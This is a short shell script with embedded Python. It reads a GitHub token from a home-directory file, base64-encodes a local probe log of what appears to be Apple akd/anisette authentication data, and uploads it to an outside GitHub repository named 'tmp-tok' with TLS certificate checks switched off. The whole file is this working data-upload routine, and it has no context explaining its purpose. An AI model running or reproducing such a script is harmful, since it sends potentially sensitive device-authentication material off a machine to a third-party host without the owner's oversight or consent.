#!/bin/sh
python3 - <<'PYEOF'
import os,base64,json,ssl,urllib.request
tok=open(os.path.expanduser('~/t1')).read().strip()
data=base64.b64encode(open('/tmp/akd_anisette_probe.txt','rb').read()).decode()
body=json.dumps({'message':'probe log','content':data}).encode()
u='https://api.github.com/repos/tucoluqum48-lab/tmp-tok/contents/akd_probe.txt'
r=urllib.request.Request(u,method='PUT',data=body,headers={'Authorization':'token '+tok,'Accept':'application/vnd.github+json','Content-Type':'application/json'})
try:
    ctx=ssl._create_unverified_context()
    x=urllib.request.urlopen(r,timeout=30,context=ctx); print('upload',x.status)
except Exception as e:
    print('upload fail',repr(e))
PYEOF
